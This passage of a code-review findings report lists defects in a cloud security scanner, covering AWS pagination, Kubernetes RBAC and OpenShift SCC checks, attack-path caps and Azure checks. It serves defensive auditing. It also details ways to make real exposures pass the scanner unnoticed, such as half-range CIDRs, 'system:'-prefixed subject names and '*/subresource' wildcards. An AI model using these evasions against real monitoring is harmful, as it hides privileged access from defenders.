**#46 · HIGH · REPRODUCED.** Listings are read as one page in sections the conformance estate never scripts: resources past the page boundary are never evaluated and nothing says so
`engine/aws_live_scanner.py:7503`

Several sections call the list operation once and ignore the continuation token: glacier.list_vaults (7503), cog.list_user_pools(MaxResults=60) (16554), sfn.list_state_machines (11580), ec.describe_replication_groups (11063), ecr.describe_repositories (6536), r53.list_hosted_zones (8018/8050), r53d.list_domains (8085), sm.list_notebook_instances (15968), bk.list_backup_vaults (6841). The botocore model in this venv documents the page sizes: Glacier ListVaults "The default limit is 10", StepFunctions "The default is 100", ElastiCache "Default: 100 ... maximum 100", route53domains "Default: 20", Cognito MaxResults required (scanner passes 60). Estates answering as AWS does: 11 Glacier vaults where the 11th ('legal-hold-archive') has a Principal '*' access policy -> 10 PASS GLC-01 rows, no row naming the 11th, one ListVaults call; 61 Cognito pools where the 61st has MFA off and a 6-char password policy -> 180 PASS rows, none for 'customer-login'. coverage.complete=True in both. Under the repo's own FakeSession(paged=True) (the conformance suite's every-page-is-read property) GLACIER, COGNITO, STEPFUNCTIONS and ELASTICACHE each lose every row of the second resource with no new row; a sweep found 18 sections that lose rows in paged mode. tests/_plugin_conformance.py states this limit itself ("An estate that never scripts a resource never tests the pagination of its list") but no report output does.

*Expected:* Every page read (get_paginator / _paginate_strict / _tokens, as other sections already do), or a truncation row when a continuation token is returned and not followed.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Route these listings through _paginate_strict/_tokens, and extend the golden 'exposed' estate (or a second conformance estate) with two resources per listing so the every-page property actually exercises them. Of the 18 sections the sweep flagged, the EC2 Describe* ones return everything without MaxResults in real AWS and are fake-only; the ones named above have documented page limits.

**#47 · MEDIUM · REPRODUCED.** A refused or throttled read is reported as a FAIL asserting a fact nobody observed, with severity and a remediation command: WAF-02, EFS-02 (and EFS-03 as WARN)
`engine/aws_live_scanner.py:10556`

(1) WAF-02: web ACL prod-acl has a logging configuration (baseline PASS "WAF logging enabled"). With wafv2:GetLoggingConfiguration answering AccessDenied or ThrottlingException, `except ClientError:` writes FAIL "WAF logging NOT configured | prod-acl" (MEDIUM) with the remediation `aws wafv2 put-logging-configuration ...`. (2) EFS-02: file system shared-home has an aws:SecureTransport deny policy (baseline PASS). With efs:DescribeFileSystemPolicy refused or throttled, `except Exception:` (line 12321) writes FAIL "No file system policy enforcing TLS" with remediation `aws efs put-file-system-policy --file-system-id <FS_ID> --policy ...`, which would overwrite the policy that actually exists. (3) EFS-03: efs:DescribeBackupPolicy refused -> WARN "Automatic backups=OFF" for a file system whose backups are ENABLED. coverage.complete stays True and missing_actions is empty in all cases. The _read_failed docstring describes exactly this class as a defect already removed from 22 call sites; these remain. The sweep also showed ORG-02/ORG-05/ORG-06, S3-07 and AILOG-02 producing a FAIL from a refused/throttled read on synthetic data (not individually reproduced on a realistic estate).

*Expected:* Only the service's 'not configured' error code (WAFNonexistentItemException, PolicyNotFound / FileSystemPolicyNotFound) is the finding; any other failure is NOT EVALUATED via _read_failed.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Match the specific not-found error code for the FAIL branch and send everything else to _read_failed, as the other 22 sites were converted.

### Kubernetes

**#48 · HIGH · CONFIRMED.** Any subject whose name starts with "system:" is treated as a Kubernetes component, so cluster-admin bound to OpenShift's system:authenticated:oauth (every logged-in user) passes K8S-RBAC-01, K8S-RBAC-02 and K8S-KIEM-01 and the scan grades A.
`engine/k8s_core.py:424`

Input: an OpenShift cluster (API groups config.openshift.io and security.openshift.io) with one operator ClusterRoleBinding, cluster-admin -> Group system:authenticated:oauth. is_system_subject() ends with `return name.startswith("system:")`, and ANON_GROUPS (line 24) matches only three exact names, so the binding is skipped by all three checks. The same happens for an operator-chosen User such as system:backdoor. The identical binding to Group system:authenticated fails both RBAC checks.

*Expected:* A FAIL on K8S-RBAC-01 and K8S-RBAC-02 naming the binding. Only names known to be components (system:masters, system:kube-*, system:node:*, kube-* service accounts) should be exempt; an unrecognised system: name should be reported or at least WARN.

*Verification:* Rerun with an independent script. Not verified from a quoted page in this session: that OpenShift's group for OAuth-authenticated users is system:authenticated:oauth.

*Fix hint:* Replace the prefix test with an allowlist of component names and prefixes, and add system:authenticated:oauth to the broad/anonymous set. No test pins the oauth group; tests/test_k8s_azure_review_regressions.py::test_r21_which_system_names_are_components pins only the listed names.

**#49 · HIGH · CONFIRMED.** The OpenShift SCC checks recognise only three exact group names as broad, so a privileged SCC usable by system:authenticated:oauth or by User system:anonymous passes K8S-OCP-01/02/03.
`engine/k8s_adapters.py:100`

Input: OpenShift cluster with the shipped SCCs plus one SCC `legacy` (allowPrivilegedContainer, allowHostDirVolumePlugin, RunAsAny) whose groups are [system:authenticated:oauth]. _broad() matches only system:authenticated, system:unauthenticated and system:serviceaccounts. The RBAC path (subjects(), line 144) looks only at kind Group, so a ClusterRoleBinding granting `use` on the privileged SCC to User system:anonymous, or to Group system:authenticated:oauth, is also not counted. All four variants return PASS.

*Expected:* FAIL on K8S-OCP-01 (and -02/-03 where the SCC allows those powers) naming the constraint and the group. system:authenticated:oauth is every user who logged in through OpenShift's OAuth server; system:anonymous is the same population as system:unauthenticated, which the check does treat as broad.

*Verification:* Rerun. This is code merged two days ago (k8s_adapters.BROAD_GROUPS).

*Fix hint:* Add system:authenticated:oauth to _broad, and treat a User subject named system:anonymous as broad in both the SCC's users list and the RBAC subjects. tests/test_k8s_adapters.py parametrises only the three names.

**#50 · MEDIUM · REPRODUCED.** A get on one named Secret (resourceNames) is reported as HIGH "can read Secrets", as an escalation to cluster-admin, and as a pod that "takes over the cluster"; K8S-RBAC-03's own remediation command creates exactly that role.
`engine/k8s_core.py:321`

Input: Role `secret-reader` in namespace app with rule {apiGroups:[""], resources:[secrets], verbs:[get], resourceNames:[my-tls]}, bound to ServiceAccount app/web, which pod web-0 runs as. rule_grants() ignores resourceNames by design (docstring line 324). K8S-RBAC-03's remediation (engine/k8s_checks.py line 188) is `kubectl create role secret-reader --verb=get --resource=secrets --resource-name=<NAME> -n <NS>`, and its last step is "Re-scan and confirm the subject no longer appears". Applying it produces this role, which fails three HIGH checks. K8S-KIEM-02's row (k8s_kiem.py line 430) also states the takeover unconditionally although the graph edge it comes from is conditioned.

*Expected:* A rule narrowed by resourceNames to specific Secrets should not be "read every Secret" or a route to cluster-admin; at most a WARN naming the Secrets. The remediation a check prints must clear that check. K8S-KIEM-02 should not say "takes over the cluster" for a namespace-scoped, conditioned reach.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* For get/update/patch/delete on secrets, treat a non-empty resourceNames as a narrowed grant (list and watch cannot be narrowed that way). Say "within its namespace" in the K8S-KIEM-02 row when the reach is conditioned. No test pins resourceNames on Secrets.

**#51 · MEDIUM · CONFIRMED.** An operator-created service account in kube-system that holds cluster-admin through an operator-created binding is reported as "Only Kubernetes' own components hold cluster-wide administration".
`engine/k8s_core.py:414`

Input: ServiceAccount kube-system/admin-user (the common dashboard-admin or Helm-2 tiller pattern), a pod kube-system/dashboard running as it, and an unlabelled ClusterRoleBinding admin-user -> cluster-admin. is_system_subject() returns True for every ServiceAccount in a kube-* namespace, so K8S-RBAC-02 skips the binding (k8s_checks.py line 711), K8S-KIEM-01 records no escalator, and K8S-KIEM-02 does not report the pod. The binding is not an rbac-defaults one, so it is operator-made, and the PASS text asserts the opposite.

*Expected:* K8S-RBAC-02 FAIL naming ClusterRoleBinding admin-user, and K8S-KIEM-02 naming the pod. A binding without the rbac-defaults label is not Kubernetes' own, whatever namespace its subject is in; if the exemption is kept, the PASS must not claim only Kubernetes' components hold admin.

*Verification:* Read: is_system_subject returns True for every ServiceAccount in a system namespace.

*Fix hint:* Exempt a kube-* service account only when the binding itself carries kubernetes.io/bootstrapping: rbac-defaults. Pinned by tests/test_k8s_azure_review_regressions.py::test_r21_which_system_names_are_components (ServiceAccount kube-system/coredns is a component); the pin produces the misleading PASS above.

**#52 · MEDIUM · CONFIRMED.** When GET /apis fails on an OpenShift cluster, the three SCC checks report NOT APPLICABLE, the SCC list is never requested and the coverage ledger records no gap.
`engine/k8s_source.py:481`

Input: an OpenShift cluster with a privileged SCC granted to system:authenticated, where the one GET /apis in discover() answers 429, 403 or no answer. discover() swallows the failure as groups=[], the distribution becomes generic, adapter_reads() returns nothing, and k8s_checks.evaluate (line 1013) emits an INFO saying "nothing the API server said identifies this one as openshift" although the API server was never heard on that question. ClusterInfo does not distinguish "no groups" from "groups not read". A related smaller case: an empty SCC list yields INFO "not evaluated" with nothing on the ledger either.

*Expected:* When /apis was not read the distribution is not established: the distribution-only checks should be NOT EVALUATED with a ledger gap naming the failed read (and the denied grant on a 403), never NOT APPLICABLE.

*Verification:* Read: discover() turns a failed /apis read into an empty group list. This is code merged two days ago.

*Fix hint:* Carry a groups_read flag (or None) on ClusterInfo; when it is false, mark DISTRO_ONLY checks NOT EVALUATED and note the gap. The docstring of adapter_reads and tests/test_k8s_adapters.py::test_only_the_security_group_triggers_the_read pin `adapter_reads(None) == ()`, but nothing pins the NOT APPLICABLE wording for an unread /apis.

**#53 · MEDIUM · CONFIRMED.** The RBAC rule matcher accepts "resource/*", which Kubernetes does not treat as a wildcard, and does not accept "*/subresource", which it does: nodes/proxy, serviceaccounts/token and pods/exec granted in that form pass every check.
`engine/k8s_core.py:329`

Input: ClusterRole with resources ["*/proxy"], verbs get/create, bound cluster-wide to User mallory; likewise ["*/token"] create and ["*/exec"] create. rule_grants() matches `*`, the exact resource, or `<top>/*`. The outcome: K8S-RBAC-08, K8S-RBAC-11 and K8S-KIEM-01 PASS, and K8S-RBAC-04 (wildcards) also PASS because it looks only for a bare `*`. Conversely resources ["nodes/*"] is reported as HIGH nodes/proxy access. The Kubernetes side is from memory of the authorizer's ResourceMatches (pkg/apis/rbac/v1/evaluation_helpers.go: `*`, exact, or `*/<subresource>`), which could not be checked offline; the product behaviour is reproduced.

*Expected:* A rule whose resources contain `*/proxy` grants nodes/proxy and should FAIL K8S-RBAC-08 and K8S-KIEM-01 (and `*/token` K8S-RBAC-11); `nodes/*` matches only a resource literally named that and should not be reported as nodes/proxy.

*Verification:* Read: rule_grants accepts '<resource>/*' and has no branch for '*/<subresource>'.

*Fix hint:* In rule_grants, for a subresource target match `*/<sub>` instead of `<top>/*`, and have _rules_wildcard count `*/...` entries. Verify against the Kubernetes source before changing; no test covers either form.

**#54 · MEDIUM · REPRODUCED.** Any fail-closed validating webhook whose rule covers pod creation earns full admission credit, even when its objectSelector or scope means it never sees most pods, so K8S-ADM-01 and K8S-PSA-01 pass with a privileged pod running.
`engine/k8s_core.py:459`

Input: one ValidatingWebhookConfiguration, failurePolicy Fail, rule pods/CREATE, with objectSelector matchLabels {verify-signature: "true"} (it validates only pods carrying that label); no namespace has a Pod Security label; a privileged pod runs in app. enforcing_webhooks() reads failurePolicy, rules and namespaceSelector only. A second variant with rules `*`/`*` and scope: Cluster (which can never match a namespaced pod) gets the same credit. namespace_policy()'s own docstring says "a selector this cannot evaluate is not credit", but that is applied to namespaceSelector alone.

*Expected:* A webhook narrowed by objectSelector, matchConditions or scope: Cluster should not make a namespace "enforced": the rows should stay WARN (not established), as they do for a namespaceSelector the code cannot evaluate.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In enforcing_webhooks skip (or mark undetermined) a webhook with a non-empty objectSelector or matchConditions, and a rule whose scope is Cluster.

**#55 · LOW · REPRODUCED.** The Kubernetes finding catalog takes a check's severity and status from the first row seen, so a check with WARN rows before a FAIL row is listed as LOW / WARN and ranked below the real severity.
`engine/k8s_checks.py:603`

Input: tests/_fake_k8s.exposed_cluster() through the plugin and hub.cnapp_service.serialize_scanner. K8S-PSA-01 (declared MEDIUM) emits WARN rows for namespaces default and app, then a MEDIUM FAIL for namespace web (Pod Security set to privileged). _build_finding_catalog() creates the entry from the first row (WARN rows are always stamped LOW by _result) and never raises it, so the serialised finding_catalog, which the console's Findings queue reads, shows the check as LOW / WARN at rank 26 of 27 with three affected namespaces. Any check that can mix WARN and FAIL is affected (K8S-OCP-01..03, K8S-KIEM-03/05, the runner CVE checks).

*Expected:* The entry should carry the worst status and severity among its rows: K8S-PSA-01 MEDIUM / FAIL, ranked with the MEDIUM checks.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* When a later row is a FAIL (or is more severe), update the entry's status and severity before sorting.

### Attack paths and choke points

**#56 · HIGH · REPRODUCED.** A role mesh exhausts the frozen path engine's step budget and the AWS scan reports PATHS-01 PASS 'No end-to-end attack paths found' while ATTACK-01 CRITICAL fires in the same report
`engine/aws_live_scanner.py:22215`

Whole scan through tests/_fake_aws.FakeSession of the golden 'exposed' estate plus one more exposed instance (eni-0 / i-0) whose role is one of 24 or more roles that trust each other by ARN (none can escalate). aws_correlate.enumerate_paths walks eni-0 first, spends its 250,000-step STEP_BUDGET in the mesh (aws_correlate.py:380-385) and returns [] without saying so. _check_correlate then emits PASS PATHS-01, attack_paths and choke_points are empty, no EASM-01 or CHOKEPOINT-01 fires, and the hub payload says coverage.complete = True. The golden estate's own internet -> i-1 -> app-role -> admin path is still in the graph and ATTACK-01 still fails for it. Threshold measured: 23 roles reports the path, 24 reports PASS. Fewer roles suffice when several exposed hosts enter the mesh, since the budget is shared across the whole walk.

*Expected:* When the search budget ran out, PATHS-01 must be NOT EVALUATED (or a stated partial result) and the scan's coverage must be incomplete; never a PASS and never an empty attack_paths block read as clean. cnapp_correlate already reports step_budget_exhausted in stats; the per-account AWS scan has no equivalent.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* aws_correlate is SHA-pinned, so detect it in the caller: run the per-account search through cnapp_estate.enumerate_estate / cnapp_correlate with stats (per component, budget reported), or at minimum compare with g.reachable('internet', E_PATH) to the admin/crown terminals and emit NOT EVALUATED plus a coverage gap when a terminal is reachable but no path was returned.

**#57 · HIGH · KNOWN.** The per-account AWS ranked list drops the one unconditioned CRITICAL route behind 25 conditioned detours and reports '0 CRITICAL', with no CHOKEPOINT-01 and no EASM-01
`engine/aws_correlate.py:409`

Whole scan (fake session) of the golden 'exposed' estate plus 30 roles that trust app-role and can escalate only under an MFA Condition. The frozen engine keeps the first PER_PAIR_CAP=25 routes its walk meets for the single (internet, admin) pair; CAN_ASSUME sorts before CAN_PRIVESC_TO, so 25 conditioned detours fill the pair and the golden estate's own unconditioned route (... -> app-role -> admin, score 80 CRITICAL) is never recorded. The report then contradicts itself: ATTACK-01 FAIL/CRITICAL for i-1, but PATHS-01 says 0 CRITICAL with top score 23, attack_paths holds 25 LOW paths, no CHOKEPOINT-01 and no EASM-01 fire, and nothing declares that the list was cut. This is review R-09, fixed in cnapp_correlate and deliberately left in the frozen engine; tests/test_cnapp_correlate.py::test_r09_the_direct_escalation_survives_a_pair_full_of_conditioned_detours pins the frozen behaviour. The limitation is stated only in the cnapp_correlate docstring, not in any output.

*Expected:* The ranked list's top entry should be the unconditioned 80/CRITICAL route (as cnapp_correlate returns for the same graph), PATHS-01 should count 1 CRITICAL, CHOKEPOINT-01 and EASM-01 should fire, and the output should say that the pair held more routes than it keeps.

*Verification:* Recorded as R-09 in the 2026-11-09 review and deliberately left in the byte-frozen aws_correlate. Still reproduces; the report does not say so.

*Fix hint:* Move the per-account AWS scan onto cnapp_correlate.enumerate_paths(vocab=AWS, admin_ids={admin}, stats=...) behind the existing differential test (identical below the cap), and surface stats['pair_cap_hit'] as a caveat. That is an intended golden change only where a pair overflows.

**#58 · HIGH · REPRODUCED.** A GuardDuty detection on an internet-exposed, admin-capable instance is not escalated to an incident when the instance is past the 25-route cap
`engine/aws_cdr.py:347`

Whole AWS scan (fake session) of 40 identical exposed instances, each with its own role that can attach policies (ATTACK-01 FAIL/CRITICAL on all 40). The same GuardDuty 'Backdoor:EC2/C&CActivity' finding (severity 8.0) is then run through aws_cdr.compute_detection_verdicts over the stored graph_full, once for i-02 and once for i-40. compute_detection_verdicts decides on_attack_path from aws_correlate.enumerate_paths, which keeps 25 routes for the (internet, admin) pair. i-02 is on a kept route: incident, priority 90 CRITICAL. i-40 is not: on_attack_path False, incident False, priority 40 MEDIUM, in the same verdict that says reachable_from_internet True. The verdict carries no reachability_complete flag (the GCP/Azure engines do, via cnapp_estate.paths_through), so nothing says the search was bounded. cnapp_estate's docstring describes this exact defect as fixed ('a detection on any other path's node read as not on a path') but the AWS path still has it.

*Expected:* Both detections are on identical internet -> instance -> role -> admin paths and both should escalate to a CRITICAL incident; where the bounded search cannot settle a node the verdict should say so (reachability_complete False), as gcp_cdr/azure_cdr do.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Have aws_cdr ask cnapp_estate.paths_through (AWS vocabulary, the account's admin) for the paths through the detected nodes, as the GCP and Azure detection engines do, and carry its unsettled set as reachability_complete.

**#59 · MEDIUM · REPRODUCED.** The per-account AWS ranked list is silently cut to 25 routes per (internet, admin): PATHS-01, EASM-01, the external surface, choke counts and report.html all read as the whole picture
`engine/aws_live_scanner.py:22221`

Whole AWS scan (fake session) of the golden 'exposed' estate with 40 such instances instead of 1. Every exposed host's path ends at the one admin capability, so all of them share the (internet, admin) pair and the frozen engine keeps 25. ATTACK-01 fails for 40 instances, but PATHS-01 says '25 attack path(s) ranked', report.json and the hub payload list 25, EASM-01 'VALIDATED EXTERNAL EXPLOIT PATH' fires for 25 assets only, and the external surface grades the other 15 identical assets HIGH instead of CRITICAL (validated_paths 25, reaches_admin 25 of 40). CHOKEPOINT-01 reads 'severs 1/25'. Nothing in report.json, the hub payload or its coverage block declares a cap (the account summary's attack_paths_total is therefore 25 too). In an engine-level case with 30 own-role hosts plus 40 hosts funnelled through one shared role, that role, the real choke point for 40 of 70 paths, is not among the reported choke points at all. Separately, save_html renders self.attack_paths[:8] (line 23416) with no 'N of M': 20 paths give 8 cards under an unqualified 'Attack paths' heading.

*Expected:* A capped list declares its cap: PATHS-01 and the attack_paths block should say more routes exist than are listed (cnapp_estate.ranked_caveat does this for the other clouds), EASM-01 and the surface severity should not depend on which 25 hosts the walk met first, and report.html should say '8 of N'.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Same move as the R-09 fix: search through cnapp_correlate/cnapp_estate with stats and attach ranked_caveat to the AWS scan; decide EASM-01 by reachability rather than membership in the capped list; add 'showing 8 of N' to the HTML section.

**#60 · MEDIUM · REPRODUCED.** A non-AWS scope's summary and /org/clouds report the stored 200-path cap as the total number of attack paths, and drop the caveat that says otherwise
`hub/cnapp_service.py:2182`

tests/_synthetic_azure.build(3, max_per_shape=40) scanned through the real Azure collector and analysis, serialised with serialize_scanner. The engine found 2,780 paths and stored the top 200 (azure_graph.py:2138), stating so in a scan caveat. PlatformService._summary_of then emits attack_paths_total: 200 from the length of the stored list; capped()'s own contract for that field is 'how many there were before the cap'. The summary has no 'caveats' key, so the Overview (frontend/src/routes/Overview.tsx:447 reads attack_paths_total as the path count) shows 200. clouds() (line 1224) likewise adds len(stored)=200 to attack_paths and 200 to critical_attack_paths with no qualifier. The same holds for GCP and Kubernetes scans (paths = res.paths[:TOP_N]). Only GET /scopes/{uid}/paths carries the caveat.

*Expected:* attack_paths_total should be the number found (2,780), or the summary and the clouds roll-up should carry the scan's ranked-list caveat / a 'partial' marker so that 200 is not presented as the estate's path count.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Store the found count beside the capped list (e.g. attack_paths_found from EstatePaths) and have _summary_of / clouds() use it for the total, or pass p['caveats'] through _summary_of and mark the cloud row's path counts as lower bounds.

**#61 · MEDIUM · REPRODUCED.** Kubernetes choke points claim is_true_choke and a fully blocked cluster-admin target from a capped path list; removing the node leaves 40 pods that still reach cluster-admin
`engine/k8s_kiem.py:457`

k8s_kiem.analyze over fake API objects: 230 pods run as service account 'batch' and 40 as 'web', and both accounts can list Secrets cluster-wide (an escalation to cluster-admin). 270 paths are found, the top 200 are listed (all through 'batch', by sort order), and C.choke_points is called without a graph-backed dominates (the AWS, Azure and GCP callers all pass one precisely because 'the enumerated path set is bounded'). The one choke point reported is 'batch': paths_severed 200 of total_paths 200, is_true_choke true, targets_fully_blocked [cluster-admin]. Re-walking the graph with 'batch' removed, 40 pods still reach cluster-admin through 'web', which is not listed as a choke point at all. The scan caveat says a choke point's COUNT covers only the listed paths; it does not withdraw the dominance claim. With 30+30 pods (no cap) the same code correctly reports both accounts with is_true_choke false.

*Expected:* is_true_choke false and targets_fully_blocked empty for 'batch' (another route to cluster-admin exists), decided by reachability on the graph with the node removed, as the other clouds do.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Pass dominates= to C.choke_points in k8s_kiem (reachability from the pod sources with the node removed, as cnapp_estate._dominator_check does), or compute chokes inside enumerate_estate(with_chokes=True).

**#62 · MEDIUM · REPRODUCED.** Finding a CVE on a host lowers the score of its path to admin: an exposed, actively threatened admin-capable host scores 90 with no CVE and 81 with a known-exploitable one
`engine/aws_correlate.py:287`

_make_path sets exploitability to 1.0 for an admin path only when NO vulnerability edge exists on it (elif X <= 0.0); once any HAS_VULN edge is present its own factor (0.90 exploit available, 0.55-1.0 by EPSS, 0.10 with no EPSS) replaces the 1.0. Engine run on a hand-built graph (exposed EC2, THREAT_ON, unconditioned privesc to admin): no CVE scores 90; adding a CVE with exploit_available=YES scores 81; EPSS 0.02 or no EPSS scores 80 (the floor). With a conditioned hop: 38 with no CVE, 35 with an exploitable CVE, 4 with a CVE lacking EPSS. The committed console fixture shows it: frontend/public/sample account 234567890123 ships a path at 19 ('exploit 0.74', driving VULN-01:CVE-2023-4911); re-running the engine on that fixture's own graph without the HAS_VULN edge gives 26. The same code is in cnapp_correlate._make_path (lines 172-178), so every cloud's ranking inherits it.

*Expected:* Additional exploit evidence on a path must never rank it below the same path without it: for an admin terminal the exploitability factor should be max(1.0-baseline, vuln factor), i.e. a CVE can raise (KEV boost) but not lower the score.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* For terminal_kind == 'admin' use X = max(1.0, X) (the admin route needs no exploit) in cnapp_correlate._make_path; aws_correlate is frozen, so the AWS side changes only when the per-account scan moves to the neutral engine (a deliberate golden change).

**#63 · LOW · REPRODUCED.** The path rationale states an equation that is false whenever the unconditioned floor decided the score, and hard_floor_applied says no floor was applied
`engine/aws_correlate.py:321`

The rationale is always formatted 'score N = exposure x exploit x impact x reach x boost', but for an unconditioned path the score is raised to floor_unconditioned=80 (line 312) with no note, whereas a capped conditioned path gets '[capped: condition-guarded hop]'. The committed golden tests/golden/exposed/report.json and report.html print 'score 80 = exposure 0.90 x exploit 1.00 x impact 1.00 x reach 0.66 x boost 1.00' (the factors multiply to 60) with hard_floor_applied: false. Measured over outputs: 43 of the 44 paths in the committed Azure sample fixture and 2,349 of 2,788 paths in a large synthetic estate have a stated score that differs from the product of their own published factors. The extreme case from the engine: 'score 80 = exposure 0.90 x exploit 0.10 x impact 1.00 x reach 0.66 x boost 1.50' (product 9). The console compensates (frontend/src/lib/riskfactors.ts labels the score as floor-determined), but report.json, report.html (the 'prat' line), the copilot corpus and the API carry the bare equation. Byte-pinned by the golden harness and test_correlate_frozen.

*Expected:* The rationale should say when a floor set the number (for example 'score 80 [floor: unconditioned path to admin; factors give 60]') and the path should carry a flag for the unconditioned floor the way it does for the KEV floor, so the published factors and the published score agree in every output, not only in the console.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In cnapp_correlate._make_path append a floor note to the rationale and expose a floor flag; for AWS this is an intended golden change once the per-account scan uses the neutral engine. Until then save_html can append the note itself when round(product) != score.

### Azure

**#64 · HIGH · REPRODUCED.** The Azure finding catalog keeps the first row's status and severity, so a check with CRITICAL or HIGH FAIL rows is listed as a LOW warning.
`engine/azure_checks.py:538`

AzureScan._build_finding_catalog takes status and severity from the first FAIL/WARN row of a check and never upgrades them. Input: two public IPs in Resource Graph order, 'a-unreported' (no SKU, so WARN, forced to LOW) and 'b-basic' (Basic SKU, FAIL, CRITICAL). The catalog entry for AZ-PIP-01 is status WARN, severity LOW, and the scope summary's severity_counts shows CRITICAL 0. The committed console sample has the same defect: AZ-STG-01 (HIGH, anonymous blob access allowed, with FAIL rows) and AZ-STG-05 are listed as WARN/LOW. The AWS builder already fixed this exact defect (engine/aws_live_scanner.py:22946-22956, whose comment says connector severity floors read this entry); the Azure copy did not get the fix.

*Expected:* The entry is the check's verdict: status FAIL if any row failed, at the most severe severity any row carried (AZ-PIP-01 FAIL/CRITICAL, AZ-STG-01 FAIL/HIGH), and severity_counts counts it there.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Port the AWS builder's two lines: set e['status']='FAIL' when any row is FAIL and keep the most severe row severity. Then regenerate the scope samples (scripts/gen_scope_samples.py).

**#65 · HIGH · REPRODUCED.** An NSG that admits the whole internet as two half-ranges reads as closed, so the NSG checks and every VM attack path PASS.
`engine/azure_graph.py:397`

internet_source() treats only '*', 'Internet', 'Any' and a /0 as the internet. Input: the exposed estate's Owner VM (vm-web, public IP, nsg-open) with its SSH rule's source changed from '*' to sourceAddressPrefixes ['0.0.0.0/1','128.0.0.0/1'], which is every IPv4 address. AZ-NSG-01 turns PASS, the internet EXPOSED_TO edge to nic-web disappears, AZ-PATH-01/02/04/07 all PASS, ranked attack paths go from 2 to 0, and there is no caveat (coverage.complete stays True). A single 0.0.0.0/1 does the same. AZ-AKS-02 has the same gap: authorizedIPRanges ['0.0.0.0/1','128.0.0.0/1'] is PASS 'restricted to authorized IP ranges'. The roadmap (docs/MULTICLOUD_ROADMAP.md line 594) lists 'narrower-than-internet source ranges in NSG rules' as not done, but no output says so. The GCP side fixed the same input (tests/test_gcp_graph.py:96, tests/test_gcp_review_lows.py R-72).

*Expected:* A source set whose union covers the internet (or a large share of it) is an internet source. At minimum a public range wider than one site makes the exposure undetermined (WARN on the NSG checks and on every path through the VM), never PASS 'No internet-reachable VM ...'.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Judge the union of a rule set's public sources per port, as gcp_graph does. Until then, return 'undetermined' from nsg_evaluate for an Allow whose source is a public CIDR wider than a declared threshold, and apply the same union test in azure_checks._aks_api.

**#66 · MEDIUM · REPRODUCED.** AZ-ENT-01 reports "requires MFA for all users" for a Conditional Access policy that excludes the Global Administrator role, a whole group, all guests, or applies only to some devices.
`engine/azure_entra.py:249`

_narrowing() ignores conditions.users.excludeRoles / excludeGroups / excludeUsers, conditions.devices.deviceFilter and conditions.authenticationFlows. With security defaults off and one enabled all-users, all-apps MFA policy, each of these gives PASS with the message "Conditional Access policy 'mfa-all' requires MFA for all users": excludeRoles=[Global Administrator template id], excludeGroups=['grp-all-staff'], excludeUsers=['GuestsOrExternalUsers'], a device filter that includes only non-compliant devices, and authenticationFlows limited to deviceCodeFlow. The code comment says user and group exclusions are deliberately not counted (break-glass practice), and tests/test_azure_hunt.py::test_an_unconditional_mfa_policy_still_passes pins a single excluded user id. Nothing pins excluded roles, groups, guests or device filters, and the PASS message names no exclusion.

*Expected:* An excluded directory role, an excluded group, the GuestsOrExternalUsers exclusion, a device filter or an authentication-flow condition is a narrowing: FAIL, or at least WARN naming the exclusion, since the scan cannot know how many identities it removes. A PASS should state any exclusions it accepted.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Add excludeRoles, excludeGroups, the GuestsOrExternalUsers / excludeGuestsOrExternalUsers forms, devices.deviceFilter and authenticationFlows to _narrowing. Keep a small excludeUsers list of object ids as the accepted break-glass case and say so in the PASS text.

**#67 · MEDIUM · DUPLICATE.** An Azure scan's compliance scorecard can never show a passed control, and its CIS row is the AWS Foundations universe.
`engine/azure_checks.py:560`

_result() attaches the compliance mapping only to FAIL and WARN rows; PASS rows carry {}. compliance_scorecard() counts a control as assessed/passed only from the tags on a PASS row, so for any Azure scope controls_passed is 0 and pass_rate is 0.0 in every framework. Input: six well-configured resources plus the passing Entra estate, 35 PASS rows. NIST IA-2(1), which AZ-ENT-09 and AZ-ENT-10 both PASS, is listed under not_evaluated_controls. The 'CIS' row is 65 controls, 65 not evaluated: that is the AWS benchmark's universe, and CIS-AZURE (declared a native framework) is not in the scorecard at all. The committed console sample shows the same: 112 PASS rows, controls_passed 0 in all five frameworks. GET /scopes/{uid}/summary serves this block (PlatformService._summary_of).

*Expected:* PASS rows carry their check's compliance mapping so a control every check passes is counted passed. An Azure scope's scorecard is scored against the Azure checks' control universe (including CIS-AZURE), not against 65 AWS CIS controls reported as not evaluated.

*Verification:* Same defect as #17, and its second half is #26.

*Fix hint:* Set compliance=dict(d.compliance) on PASS rows in _result (engine/gcp_checks.py line ~157 has the same shape). Build the scorecard universe per provider from the registered CheckDefs, adding CIS-AZURE as a framework column for Azure scopes.

**#68 · MEDIUM · REPRODUCED.** posture_coverage for an Azure scan says the unevaluated checks "carry no declared severity", so six unevaluated CRITICAL path checks add nothing to the worst-case score and are not named among the largest gaps.
`hub/cnapp_service.py:315`

serialize_scanner calls aws_live_scanner.qualified_posture, which looks severities up in the AWS-only CHECK_SEVERITY (engine/aws_live_scanner.py:2672); it holds 0 'AZ-' ids. Input: the exposed estate with the vm, nic and role_assignments queries refused. 15 checks are not evaluated, 6 of them declared CRITICAL (AZ-PATH-01/02/03/04/06/07). The output says unassessed_penalty 0.0, unassessed_unknown_severity 15, worst_case_score equal to the score, and the caveat text '15 of them carry no declared severity'. 'Largest gaps' lists AZ-AGW-01 and AZ-AGW-02 (MEDIUM checks with an unreported property) because with every penalty at 0 the ranking falls back to alphabetical order. With everything denied the block reads worst_case_score 100.0. The figure is flagged as a lower bound, so this is a wrong number and wrong text rather than a clean verdict.

